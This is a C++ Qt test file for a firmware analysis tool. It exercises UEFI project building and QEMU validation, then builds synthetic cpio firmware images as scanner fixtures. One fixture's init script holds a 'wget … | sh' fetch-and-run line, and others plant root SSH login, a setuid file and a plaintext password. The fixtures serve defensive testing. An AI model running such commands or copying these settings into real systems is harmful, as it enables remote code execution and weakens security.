        const QString ws = temp_->filePath(QStringLiteral("gui-dev-workspace"));
        app_->setCurrentPage(QStringLiteral("development"));
        checkQml("development page empty");
        QVERIFY(app_->devTemplates().size() >= 6);
        app_->devPreviewProject(QStringLiteral("minimal_console"), QStringLiteral("gui-dev"), QStringLiteral("GUI Development Project"), QStringLiteral("X64"));
        QVERIFY(app_->devPreview().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->devPreview().value(QStringLiteral("files")).toList().size() >= 8);
        checkQml("development template preview");
        app_->devCreateProject(ws, QStringLiteral("minimal_console"), QStringLiteral("gui-dev"), QStringLiteral("GUI Development Project"), QStringLiteral("X64"));
        QVERIFY(waitUntil([&]() {
            return app_->devInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done") &&
                   app_->devWorkspace() == QDir(ws).absolutePath() &&
                   app_->devInspection().value(QStringLiteral("ok")).toBool();
        },
                          30000));
        QCOMPARE(app_->devInfo().value(QStringLiteral("buildAuthorized")).toBool(), false);
        QVERIFY(app_->devInspection().value(QStringLiteral("counts")).toMap().value(QStringLiteral("sourceFiles")).toInt() >= 1);
        QVERIFY(!app_->devInspection().value(QStringLiteral("descriptors")).toMap().isEmpty());
        checkQml("development workspace opened");

        QQuickWindow *window = qobject_cast<QQuickWindow *>(engine_->rootObjects().first());
        QVERIFY(window != nullptr);
        QObject *pageObj = window->findChild<QObject *>(QStringLiteral("developmentPage"));
        QVERIFY(pageObj != nullptr);
        QObject *editor = window->findChild<QObject *>(QStringLiteral("devSourceEditor"));
        QVERIFY(editor != nullptr);
        QObject *tabBar = window->findChild<QObject *>(QStringLiteral("devTabBar"));
        QVERIFY(tabBar != nullptr);
        for (int tabIndex = 0; tabIndex < 9; ++tabIndex) {
            tabBar->setProperty("currentIndex", tabIndex);
            checkQml(qPrintable(QStringLiteral("development tab %1").arg(tabIndex)));
        }
        tabBar->setProperty("currentIndex", 0);
        checkQml("development tab reset");

        // Native editor: open, modify buffer, save atomically, detect external modification, reload.
        const QString relSource = QStringLiteral("Application/MinimalConsole/MinimalConsole.c");
        QVERIFY(app_->devOpenSourceFile(relSource));
        checkQml("development source file opened");
        const QString originalText = app_->devSourceText();
        QVERIFY(!originalText.isEmpty());
        QCOMPARE(app_->devSourceLanguage(), QStringLiteral("c"));
        QTRY_VERIFY(editor->property("text").toString() == originalText);
        QTRY_VERIFY(pageObj->property("bufferDirty").toBool() == false);
        const QString savedText = QStringLiteral("/* GUI workflow original benign edit */\n") + originalText;
        editor->setProperty("text", savedText);
        QTRY_VERIFY(pageObj->property("bufferDirty").toBool() == true);
        const QString sourceAbs = QDir(ws).absoluteFilePath(relSource);
        QFile beforeSave(sourceAbs);
        QVERIFY(beforeSave.open(QIODevice::ReadOnly));
        QVERIFY(beforeSave.readAll() == originalText.toUtf8());
        beforeSave.close();
        QVERIFY(app_->devSaveSourceFile(savedText));
        QVERIFY(devIdle());
        QTRY_VERIFY(pageObj->property("bufferDirty").toBool() == false);
        QFile afterSave(sourceAbs);
        QVERIFY(afterSave.open(QIODevice::ReadOnly));
        QCOMPARE(afterSave.readAll(), savedText.toUtf8());
        afterSave.close();
        QTRY_VERIFY(app_->devSourceSha256().size() == 64);
        const QString savedSha = app_->devSourceSha256();

        // Find / goto / replace / undo / redo in the QML editor.
        pageObj->setProperty("findText", QStringLiteral("FSDEV"));
        QVariant found;
        QVERIFY(QMetaObject::invokeMethod(pageObj, "findInEditor", Q_RETURN_ARG(QVariant, found), Q_ARG(QVariant, true)));
        QVERIFY(found.toBool());
        QTRY_VERIFY(editor->property("selectionEnd").toInt() - editor->property("selectionStart").toInt() == 5);
        QCOMPARE(editor->property("text").toString().mid(editor->property("selectionStart").toInt(), 5), QStringLiteral("FSDEV"));
        QVariant gotoRet;
        QVERIFY(QMetaObject::invokeMethod(pageObj, "gotoLine", Q_RETURN_ARG(QVariant, gotoRet), Q_ARG(QVariant, 3)));
        const QString textBeforeUndo = editor->property("text").toString();
        QVERIFY(QMetaObject::invokeMethod(editor, "insert", Q_ARG(int, 0), Q_ARG(QString, QStringLiteral("/* undo */\n"))));
        QTRY_VERIFY(pageObj->property("bufferDirty").toBool() == true);
        QVERIFY(QMetaObject::invokeMethod(editor, "undo"));
        QTRY_VERIFY(editor->property("text").toString() == textBeforeUndo);
        QVERIFY(QMetaObject::invokeMethod(editor, "redo"));
        QTRY_VERIFY(editor->property("text").toString() != textBeforeUndo);
        QVERIFY(QMetaObject::invokeMethod(editor, "undo"));
        QTRY_VERIFY(editor->property("text").toString() == textBeforeUndo);

        // External modification must refuse the stale save and require reload.
        const QString externalText = savedText + QStringLiteral("/* external modification marker */\n");
        QVERIFY(test::writeFile(sourceAbs, externalText.toUtf8()));
        pageObj->setProperty("loadingEditor", true);
        editor->setProperty("text", savedText + QStringLiteral("stale editor content"));
        pageObj->setProperty("loadingEditor", false);
        QVERIFY(!app_->devSaveSourceFile(savedText + QStringLiteral("stale editor content")));
        QVERIFY2(app_->devSourceError().contains(QStringLiteral("changed externally")), qPrintable(app_->devSourceError()));
        QFile stillExternal(sourceAbs);
        QVERIFY(stillExternal.open(QIODevice::ReadOnly));
        QCOMPARE(stillExternal.readAll(), externalText.toUtf8());
        stillExternal.close();
        QVERIFY(app_->devReloadSourceFile());
        QVERIFY(QMetaObject::invokeMethod(pageObj, "forceSyncEditor"));
        QTRY_VERIFY(editor->property("text").toString() == externalText);
        QTRY_VERIFY(pageObj->property("bufferDirty").toBool() == false);
        checkQml("development source editor workflow");

        // Bounded source search and descriptor/module pages.
        app_->devSearchSources(QStringLiteral("FSDEV"));
        QVERIFY(app_->devSearchInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->devSearchHits().size() >= 1);
        checkQml("development source search");

        // Toolchain discovery/registration/revalidation.
        app_->devInspectToolchains(QString(), QString());
        QVERIFY(devIdle());
        QVERIFY(app_->devToolInspection().value(QStringLiteral("schema")).toString().size() > 0);
        const bool localUefiBuildReady = app_->devToolInspection().value(QStringLiteral("localUefiBuildReady")).toBool();
        if (!localUefiBuildReady) {
            // Reduced Qt compatibility container without mingw: still verify report export and AI context,
            // while real controlled build/validation GUI coverage runs on hosts with the required tools.
            const QString reportPath = temp_->filePath(QStringLiteral("gui-dev-report.md"));
            app_->devExportReport(QStringLiteral("markdown"), reportPath, false);
            QVERIFY(QFileInfo::exists(reportPath));
            app_->askAssistant(QStringLiteral("development"));
            QCOMPARE(app_->assistantContextInfo().value(QStringLiteral("scopeKey")).toString(), QStringLiteral("development"));
            QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
            QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
            app_->setCurrentPage(QStringLiteral("development"));
            checkQml("development page final without local build tools");
            app_->devCloseWorkspace();
            QCOMPARE(app_->devWorkspace(), QString());
            checkQml("development workspace closed without local build tools");
            return;
        }
        QCOMPARE(localUefiBuildReady, true);
        app_->devRegisterToolchain(QStringLiteral("gui-local"), QStringLiteral("GUI trusted local toolchain"), QString(), QString());
        QVERIFY(devIdle());
        QVERIFY(app_->devToolchains().size() >= 1);
        app_->devValidateToolchain(QStringLiteral("gui-local"));
        QVERIFY(devIdle());
        QVERIFY(app_->devToolchains().size() >= 1);
        QCOMPARE(app_->devToolchains().first().toMap().value(QStringLiteral("validation")).toMap().value(QStringLiteral("status")).toString(), QStringLiteral("valid"));

        // Profile save; build before authorization must fail in preflight.
        app_->devSaveBuildProfile(QStringLiteral("debug"), QStringLiteral("GUI debug profile"), QStringLiteral("gui-local"),
                                  QStringLiteral("trusted_local_freestanding_uefi"), QStringLiteral("DEBUG"), QStringLiteral("-O0"), true, 120000, false);
        QTRY_VERIFY(app_->devBuildProfiles().size() >= 1);
        app_->devRunBuild(QStringLiteral("debug"));
        QVERIFY(devIdle());
        QTRY_VERIFY(app_->devBuilds().size() == 1);
        QCOMPARE(app_->devBuilds().first().toMap().value(QStringLiteral("state")).toString(), QStringLiteral("failed"));
        QVERIFY(app_->devBuilds().first().toMap().value(QStringLiteral("error")).toString().contains(QStringLiteral("authoriz"), Qt::CaseInsensitive));
        checkQml("development unauthorized build preflight");

        // Explicit owner authorization then real controlled builds.
        app_->devAuthorizeBuild(true, QStringLiteral("Owner authorizes benign original GUI development build"));
        QVERIFY(waitUntil([&]() {
            return app_->devInfo().value(QStringLiteral("buildAuthorized")).toBool() &&
                   app_->devInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done");
        },
                          30000));
        app_->devRunBuild(QStringLiteral("debug"));
        QVERIFY(waitUntil([&]() {
            return app_->devBuilds().size() >= 2 &&
                   app_->devSelectedBuild().value(QStringLiteral("buildId")).toString().size() > 0 &&
                   app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running");
        },
                          120000));
        const QString buildId = app_->devSelectedBuild().value(QStringLiteral("buildId")).toString();
        QVERIFY(!buildId.isEmpty());
        QVariantMap appArt;
        for (const QVariant &v : app_->devSelectedBuild().value(QStringLiteral("storedArtifacts")).toList()) {
            if (v.toMap().value(QStringLiteral("kind")).toString() == QStringLiteral("uefi_application")) {
                appArt = v.toMap();
                break;
            }
        }
        QVERIFY(!appArt.isEmpty());
        const QString appArtId = appArt.value(QStringLiteral("id")).toString();
        app_->devSelectArtifact(buildId, appArtId);
        QTRY_VERIFY(app_->devArtifactInspection().value(QStringLiteral("verifiedCurrent")).toBool());
        QCOMPARE(app_->devArtifactInspection().value(QStringLiteral("artifactAnalysis")).toMap().value(QStringLiteral("formatKey")).toString(), QStringLiteral("pe32plus"));
        QCOMPARE(app_->devArtifactInspection().value(QStringLiteral("artifactAnalysis")).toMap().value(QStringLiteral("architectureKey")).toString(), QStringLiteral("x64"));
        QVERIFY(app_->devArtifactInspection().value(QStringLiteral("sourceToArtifact")).toMap().value(QStringLiteral("links")).toList().size() >= 1);
        checkQml("development build artifact inspected");

        // Open built artifact in the existing read-only analyzer and close it again.
        const int beforeImages = app_->imageCount();
        app_->devOpenArtifactInAnalyzer(buildId, appArtId);
        QVERIFY(waitUntil([&]() { return app_->imageCount() == beforeImages + 1 && app_->activeDocument() != nullptr; }, 15000));
        QVERIFY(app_->activeDocument()->name().endsWith(QStringLiteral(".efi"), Qt::CaseInsensitive));
        checkQml("development artifact in analyzer");
        app_->closeImage(beforeImages);
        QVERIFY(waitUntil([&]() { return app_->imageCount() == beforeImages; }, 10000));
        app_->setCurrentPage(QStringLiteral("development"));
        pageObj = window->findChild<QObject *>(QStringLiteral("developmentPage"));
        editor = window->findChild<QObject *>(QStringLiteral("devSourceEditor"));
        QVERIFY(pageObj != nullptr);
        QVERIFY(editor != nullptr);

        // Second identical build is deterministic; build comparison reports identical artifact hashes.
        app_->devRunBuild(QStringLiteral("debug"));
        QVERIFY(waitUntil([&]() {
            return app_->devBuilds().size() >= 3 &&
                   app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") &&
                   app_->devBuilds().first().toMap().value(QStringLiteral("state")).toString() == QStringLiteral("completed");
        },
                          120000));
        const QString buildId2 = app_->devBuilds().first().toMap().value(QStringLiteral("id")).toString();
        QVERIFY(!buildId2.isEmpty());
        QVERIFY(buildId2 != buildId);
        app_->devCompareBuilds(buildId, buildId2);
        QTRY_VERIFY(!app_->devComparison().isEmpty());
        QCOMPARE(app_->devComparison().value(QStringLiteral("identicalArtifactHashes")).toBool(), true);
        checkQml("development build comparison");

        // Structured validation profile and real isolated QEMU/OVMF validation.
        app_->devSaveValidationProfile(QStringLiteral("gui-console-pass"), QStringLiteral("GUI deterministic console validation"),
                                       QStringLiteral("gui-dev"),
                                       QStringLiteral("FSDEV:BEGIN:minimal_console,FSDEV:TEMPLATE=minimal_console,FSDEV:DONE:0"),
                                       QStringLiteral("FSDEV:TEMPLATE=minimal_console"), QStringLiteral("FSDEV:DONE:0"), 25000);
        QTRY_VERIFY(app_->devValidationProfiles().size() >= 1);
        app_->devRunValidation(buildId, QStringLiteral("gui-console-pass"));
        QVERIFY(waitUntil([&]() {
            return app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") &&
                   !app_->devValidationResult().isEmpty();
        },
                          150000));
        QCOMPARE(app_->devValidationResult().value(QStringLiteral("state")).toString(), QStringLiteral("passed"));
        QCOMPARE(app_->devValidationResult().value(QStringLiteral("ok")).toBool(), true);
        QVERIFY(app_->devValidationResult().value(QStringLiteral("assertions")).toList().size() >= 3);
        QVERIFY(app_->devValidationResult().value(QStringLiteral("missingAssertions")).toList().isEmpty());
        QCOMPARE(app_->devValidationResult().value(QStringLiteral("sourceChangedSinceBuild")).toBool(), false);
        checkQml("development isolated validation");

        // Corrupt source buffer -> controlled compiler diagnostic with structured location, then restore.
        const QString brokenText = externalText + QStringLiteral("\n#error GUI struct diagnostic\n");
        pageObj->setProperty("loadingEditor", true);
        editor->setProperty("text", brokenText);
        pageObj->setProperty("loadingEditor", false);
        QVERIFY(app_->devSaveSourceFile(brokenText));
        QVERIFY(devIdle());
        app_->devRunBuild(QStringLiteral("debug"));
        QVERIFY(waitUntil([&]() {
            return app_->devBuilds().size() >= 4 &&
                   app_->devSelectedBuild().value(QStringLiteral("buildId")).toString().size() > 0 &&
                   app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running");
        },
                          120000));
        QCOMPARE(app_->devBuilds().first().toMap().value(QStringLiteral("state")).toString(), QStringLiteral("failed"));
        bool sawCompilerDiag = false;
        for (const QVariant &dv : app_->devSelectedBuild().value(QStringLiteral("diagnostics")).toList()) {
            const QVariantMap d = dv.toMap();
            if (d.value(QStringLiteral("category")).toString() == QStringLiteral("compiler") &&
                d.value(QStringLiteral("location")).toMap().value(QStringLiteral("path")).toString().contains(QStringLiteral("MinimalConsole.c"))) {
                sawCompilerDiag = true;
                break;
            }
        }
        QVERIFY(sawCompilerDiag);
        checkQml("development compiler diagnostics");
        QVERIFY(app_->devSaveSourceFile(externalText));
        QVERIFY(devIdle());

        // Metadata-only corpus indexing and deliberate investigation case evidence.
        const QString corpusDir = temp_->filePath(QStringLiteral("gui-dev-corpus"));
        QVERIFY(app_->researchCreateCorpusAtPath(corpusDir));
        app_->devIndexInCorpus(corpusDir);
        QVERIFY(devIdle());
        QVERIFY(app_->devInfo().value(QStringLiteral("message")).toString().contains(QStringLiteral("build")));
        {
            CorpusIndex idx;
            QString err;
            QVERIFY(idx.open(corpusDir, &err));
            const QVector<CorpusLabRecord> records = idx.labRecords({}, {}, 200, 0, &err);
            bool sawProject = false, sawBuild = false, sawValidation = false;
            for (const CorpusLabRecord &r : records) {
                if (r.kind == QStringLiteral("development_project"))
                    sawProject = true;
                if (r.kind == QStringLiteral("development_build"))
                    sawBuild = true;
                if (r.kind == QStringLiteral("development_validation"))
                    sawValidation = true;
            }
            QVERIFY(sawProject);
            QVERIFY(sawBuild);
            QVERIFY(sawValidation);
            idx.close();
        }
        app_->investigationSetCorpus(corpusDir);
        QVERIFY(waitUntil([&]() { return app_->investigationInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done"); }, 30000));
        QVERIFY(app_->investigationCreateCase(QStringLiteral("gui-dev-case"), QStringLiteral("GUI development case"),
                                              QStringLiteral("Synthetic development Studio case"), QStringLiteral("open"),
                                              {QString(64, QLatin1Char('b'))}, {QStringLiteral("GUI development case note")}));
        QVERIFY(waitUntil([&]() { return app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        app_->devRecordEvidence(corpusDir, QStringLiteral("gui-dev-case"), QStringLiteral("validation"), QStringLiteral("GUI isolated validation evidence"));
        QTRY_VERIFY(app_->devInfo().value(QStringLiteral("message")).toString().contains(QStringLiteral("development_validation")));
        {
            CorpusIndex idx;
            QString err;
            QVERIFY(idx.open(corpusDir, &err));
            const QVector<CaseEvidenceRecord> ev = idx.caseEvidence(QStringLiteral("gui-dev-case"), &err);
            QCOMPARE(ev.size(), 1);
            QCOMPARE(ev.first().kind, QStringLiteral("development_validation"));
            QVERIFY(idx.caseFindings(QStringLiteral("gui-dev-case"), &err).isEmpty());
            idx.close();
        }

        // Report export (JSON + Markdown) and local AI development context.
        const QString reportPath = temp_->filePath(QStringLiteral("gui-dev-report.md"));
        app_->devExportReport(QStringLiteral("markdown"), reportPath, false);
        QVERIFY(QFileInfo::exists(reportPath));
        QFile reportFile(reportPath);
        QVERIFY(reportFile.open(QIODevice::ReadOnly));
        QVERIFY(reportFile.readAll().contains("Development"));
        reportFile.close();
        app_->askAssistant(QStringLiteral("development"));
        QCOMPARE(app_->assistantContextInfo().value(QStringLiteral("scopeKey")).toString(), QStringLiteral("development"));
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
        app_->setCurrentPage(QStringLiteral("development"));
        checkQml("development page final");

        app_->devCloseWorkspace();
        QCOMPARE(app_->devWorkspace(), QString());
        checkQml("development workspace closed");
    }

    void architectureAndMatrixWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 30000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };
        app_->setCurrentPage(QStringLiteral("architecture"));
        QVERIFY(waitUntil([&]() {
            return app_->devArchitectures().size() == 4 && app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running");
        },
                          30000));
        QCOMPARE(app_->devArchitectures().size(), 4);
        QCOMPARE(app_->devVirtualPlatforms().size(), 4);
        QVERIFY(app_->devEdk2Readiness().contains(QStringLiteral("state")));
        bool sawAarch64 = false;
        for (const QVariant &v : app_->devArchitectures()) {
            const QVariantMap a = v.toMap();
            if (a.value(QStringLiteral("architecture")).toString() == QStringLiteral("AARCH64")) {
                sawAarch64 = true;
                QVERIFY(a.value(QStringLiteral("buildBackendStates")).toMap().contains(QStringLiteral("registered_edk2_tree")));
            }
        }
        QVERIFY(sawAarch64);
        checkQml("architecture explorer populated");

        app_->setCurrentPage(QStringLiteral("matrix"));
        checkQml("build matrix page empty");
        const QString ws = temp_->filePath(QStringLiteral("gui-arch-workspace"));
        app_->devCreateProject(ws, QStringLiteral("minimal_console"), QStringLiteral("gui-arch"),
                               QStringLiteral("GUI Architecture Project"), QStringLiteral("X64"));
        const bool archWorkspaceOpen = waitUntil([&]() {
            return app_->devWorkspace() == QDir(ws).absolutePath() &&
                   app_->devInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done");
        },
                                                 30000);
        QVERIFY2(archWorkspaceOpen, qPrintable(QStringLiteral("ws=%1 exists=%2 devDir=%3 info=%4")
                                                   .arg(ws, QFileInfo::exists(ws) ? QStringLiteral("yes") : QStringLiteral("no"),
                                                        app_->devWorkspace(),
                                                        QString::fromUtf8(QJsonDocument(QJsonObject::fromVariantMap(app_->devInfo())).toJson(QJsonDocument::Compact)).left(500))));
        app_->devRefreshArchitecture(QString());
        QVERIFY(waitUntil([&]() { return app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        app_->devRegisterToolchain(QStringLiteral("gui-arch-local"), QStringLiteral("GUI local toolchain"), QString(), QString());
        QVERIFY(waitUntil([&]() {
            return app_->devToolchains().size() >= 1 && app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running");
        },
                          30000));
        app_->devSaveBuildProfile(QStringLiteral("arch-debug"), QStringLiteral("Architecture debug profile"), QStringLiteral("gui-arch-local"),
                                  QStringLiteral("trusted_local_freestanding_uefi"), QStringLiteral("DEBUG"), QStringLiteral("-O0"), true, 120000, false);
        QTRY_VERIFY(app_->devBuildProfiles().size() >= 1);
        app_->devAuthorizeBuild(true, QStringLiteral("Owner authorizes benign original multi-architecture GUI build"));
        QVERIFY(waitUntil([&]() {
            return app_->devInfo().value(QStringLiteral("buildAuthorized")).toBool() &&
                   app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running");
        },
                          30000));
        const QString items = QStringLiteral("[{\"id\":\"x64-item\",\"architecture\":\"X64\",\"backend\":\"trusted_local_freestanding_uefi\",\"profileId\":\"arch-debug\"},{\"id\":\"a64-item\",\"architecture\":\"AARCH64\",\"backend\":\"trusted_local_freestanding_uefi\",\"profileId\":\"arch-debug\"}]");
        app_->devPlanBuildMatrix(QStringLiteral("GUI architecture build matrix"), items, 1, true);
        const QVariantMap planned = app_->devSelectedBuildMatrix();
        const QString matrixId = planned.value(QStringLiteral("id")).toString();
        QVERIFY(matrixId.startsWith(QStringLiteral("bmat-")));
        const QVariantList plannedItems = planned.value(QStringLiteral("items")).toList();
        QCOMPARE(plannedItems.size(), 2);
        const QString x64State = plannedItems.at(0).toMap().value(QStringLiteral("state")).toString();
        QVERIFY(x64State == QStringLiteral("ready") || x64State == QStringLiteral("unavailable"));
        QCOMPARE(plannedItems.at(1).toMap().value(QStringLiteral("state")).toString(), QStringLiteral("unsupported"));
        checkQml("build matrix planned");
        QString buildId;
        if (x64State == QStringLiteral("ready")) {
            app_->devRunBuildMatrix(matrixId, 1, true);
            QVERIFY(waitUntil([&]() {
                return app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") &&
                       app_->devSelectedBuildMatrix().value(QStringLiteral("id")).toString() == matrixId &&
                       app_->devSelectedBuildMatrix().value(QStringLiteral("state")).toString() != QStringLiteral("planned");
            },
                              120000));
            const QVariantMap afterRun = app_->devSelectedBuildMatrix();
            QVERIFY(afterRun.value(QStringLiteral("state")).toString() == QStringLiteral("completed_with_unavailable"));
            const QVariantMap firstItem = afterRun.value(QStringLiteral("items")).toList().at(0).toMap();
            QCOMPARE(firstItem.value(QStringLiteral("state")).toString(), QStringLiteral("completed"));
            QCOMPARE(firstItem.value(QStringLiteral("cacheHit")).toBool(), false);
            buildId = firstItem.value(QStringLiteral("buildId")).toString();
            QVERIFY(buildId.size() > 0);
            app_->devRunBuildMatrix(matrixId, 1, true);
            QVERIFY(waitUntil([&]() {
                return app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") &&
                       app_->devSelectedBuildMatrix().value(QStringLiteral("id")).toString() == matrixId &&
                       app_->devSelectedBuildMatrix().value(QStringLiteral("items")).toList().value(0).toMap().value(QStringLiteral("cacheHit")).toBool();
            },
                              60000));
            QCOMPARE(app_->devSelectedBuildMatrix().value(QStringLiteral("items")).toList().at(0).toMap().value(QStringLiteral("cacheSourceBuildId")).toString(), buildId);
            app_->devCompareBuildMatrix(matrixId);
            QCOMPARE(app_->devMatrixComparison().value(QStringLiteral("schema")).toString(), QStringLiteral("firmwarescope.dev.build-matrix-comparison.v1"));
            QVERIFY(app_->devMatrixComparison().value(QStringLiteral("completedItems")).toInt() >= 1);
            checkQml("build matrix executed and compared");
        }
        // Validation matrix planning always runs; real isolated execution occurs only when QEMU/OVMF are ready.
        app_->devSaveValidationProfile(QStringLiteral("arch-val"), QStringLiteral("GUI architecture validation"), QStringLiteral("gui-arch"),
                                       QStringLiteral("FSDEV:DONE:0"), QString(), QStringLiteral("FSDEV:DONE:0"), 25000);
        QTRY_VERIFY(app_->devValidationProfiles().size() >= 1);
        if (buildId.size() > 0) {
            const QString vitems = QStringLiteral("[{\"id\":\"val-x64\",\"buildId\":\"%1\",\"platformId\":\"x86_64_q35_ovmf\",\"validationProfileId\":\"arch-val\"},{\"id\":\"val-a64\",\"buildId\":\"%1\",\"platformId\":\"aarch64_virt_qemu_efi\",\"validationProfileId\":\"arch-val\"}]").arg(buildId);
            app_->devPlanValidationMatrix(QStringLiteral("GUI validation matrix"), vitems, matrixId, 1);
            const QVariantMap vplan = app_->devSelectedValidationMatrix();
            const QString vmatId = vplan.value(QStringLiteral("id")).toString();
            QVERIFY(vmatId.startsWith(QStringLiteral("vmat-")));
            QCOMPARE(vplan.value(QStringLiteral("items")).toList().size(), 2);
            const QString vstate = vplan.value(QStringLiteral("items")).toList().at(0).toMap().value(QStringLiteral("state")).toString();
            QVERIFY(vstate == QStringLiteral("ready") || vstate == QStringLiteral("unavailable"));
            QCOMPARE(vplan.value(QStringLiteral("items")).toList().at(1).toMap().value(QStringLiteral("state")).toString(), QStringLiteral("unsupported"));
            if (vstate == QStringLiteral("ready")) {
                app_->devRunValidationMatrix(vmatId, 1);
                QVERIFY(waitUntil([&]() {
                    return app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") &&
                           app_->devSelectedValidationMatrix().value(QStringLiteral("id")).toString() == vmatId;
                },
                                  120000));
                const QVariantMap item0 = app_->devSelectedValidationMatrix().value(QStringLiteral("items")).toList().at(0).toMap();
                QVERIFY2(item0.value(QStringLiteral("state")).toString() == QStringLiteral("completed"),
                         qPrintable(QJsonDocument(QJsonObject::fromVariantMap(item0)).toJson(QJsonDocument::Compact).left(2400)));
                QCOMPARE(item0.value(QStringLiteral("validationState")).toString(), QStringLiteral("passed"));
                app_->devCompareValidationMatrix(vmatId);
                QCOMPARE(app_->devMatrixComparison().value(QStringLiteral("schema")).toString(), QStringLiteral("firmwarescope.dev.validation-matrix-comparison.v1"));
                QVERIFY(app_->devMatrixComparison().value(QStringLiteral("passedItems")).toInt() >= 1);
                checkQml("validation matrix executed and compared");
            }
        }
        app_->devRecallArchitectureContext();
        QCOMPARE(app_->assistantContextInfo().value(QStringLiteral("scopeKey")).toString(), QStringLiteral("architecture"));
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
        checkQml("architecture assistant context");
        app_->devCloseWorkspace();
        QCOMPARE(app_->devWorkspace(), QString());
        checkQml("architecture workspace closed");
    }

    void intelligenceWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 60000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };
        auto cpioHex = [](quint64 v) { return QByteArray::number(v, 16).rightJustified(8, '0'); };
        struct Entry {
            QString name;
            quint32 mode;
            QByteArray data;
        };
        auto makeCpio = [&](const QVector<Entry> &entries) {
            QByteArray out;
            quint32 ino = 1;
            auto append = [&](const Entry &e, quint32 inode) {
                const QByteArray name = e.name.toUtf8() + QByteArray(1, '\0');
                QByteArray h = QByteArrayLiteral("070701");
                h += cpioHex(inode);
                h += cpioHex(e.mode);
                h += cpioHex(0);
                h += cpioHex(0);
                h += cpioHex(1);
                h += cpioHex(1700000000);
                h += cpioHex(static_cast<quint32>(e.data.size()));
                h += cpioHex(0);
                h += cpioHex(0);
                h += cpioHex(0);
                h += cpioHex(0);
                h += cpioHex(static_cast<quint32>(name.size()));
                h += cpioHex(0);
                out += h;
                out += name;
                while (out.size() % 4 != 0)
                    out.append('\0');
                out += e.data;
                while (out.size() % 4 != 0)
                    out.append('\0');
            };
            for (const Entry &e : entries)
                append(e, ino++);
            append(Entry{QStringLiteral("TRAILER!!!"), 0, {}}, 0);
            return out;
        };
        const QString ws = temp_->filePath(QStringLiteral("gui-intel-workspace"));
        app_->setIntelWorkspace(ws);
        app_->setCurrentPage(QStringLiteral("intelligence"));
        checkQml("intelligence page empty");
        const QString advisoryPath = temp_->filePath(QStringLiteral("gui-intel-advisory.json"));
        const QJsonObject advisory{{QStringLiteral("schema"), QStringLiteral("firmwarescope.advisory-db.v1")},
                                   {QStringLiteral("datasetId"), QStringLiteral("gui-test-dataset")},
                                   {QStringLiteral("datasetVersion"), QStringLiteral("1.0")},
                                   {QStringLiteral("advisories"), QJsonArray{QJsonObject{{QStringLiteral("id"), QStringLiteral("GUI-ADV-1")}, {QStringLiteral("component"), QStringLiteral("openssl")}, {QStringLiteral("affectedVersions"), QJsonArray{QStringLiteral("1.1.1k")}}, {QStringLiteral("summary"), QStringLiteral("GUI offline advisory match test")}}}}};
        QVERIFY(test::writeFile(advisoryPath, QJsonDocument(advisory).toJson(QJsonDocument::Compact)));

        QVector<Entry> baseEntries;
        baseEntries.append({QStringLiteral("./etc"), 0040755, {}});
        baseEntries.append({QStringLiteral("./opt"), 0040755, {}});
        baseEntries.append({QStringLiteral("./var/lib/opkg"), 0040755, {}});
        baseEntries.append({QStringLiteral("./etc/sshd_config"), 0100644, QByteArrayLiteral("PermitRootLogin yes\n")});
        baseEntries.append({QStringLiteral("./opt/suid_tool"), 0104755, QByteArrayLiteral("tool\n")});
        baseEntries.append({QStringLiteral("./etc/init.d/rcS"), 0100755, QByteArrayLiteral("#!/bin/sh\nwget http://example.invalid/x | sh\n")});
        baseEntries.append({QStringLiteral("./var/lib/opkg/status"), 0100644, QByteArrayLiteral("Package: openssl\nVersion: 1.1.1k\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n")});
        QVector<Entry> targetEntries;
        targetEntries.append({QStringLiteral("./etc"), 0040755, {}});
        targetEntries.append({QStringLiteral("./opt"), 0040755, {}});
        targetEntries.append({QStringLiteral("./var/lib/opkg"), 0040755, {}});
        targetEntries.append({QStringLiteral("./etc/sshd_config"), 0100644, QByteArrayLiteral("PermitRootLogin yes\nPasswordAuthentication yes\n")});
        targetEntries.append({QStringLiteral("./opt/suid_tool"), 0104755, QByteArrayLiteral("tool\n")});
        targetEntries.append({QStringLiteral("./etc/new.conf"), 0100644, QByteArrayLiteral("password=guisecret123\n")});
        targetEntries.append({QStringLiteral("./var/lib/opkg/status"), 0100644, QByteArrayLiteral("Package: openssl\nVersion: 3.0.0\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n")});
        const QString basePath = temp_->filePath(QStringLiteral("gui-intel-base.cpio"));
        const QString targetPath = temp_->filePath(QStringLiteral("gui-intel-target.cpio"));
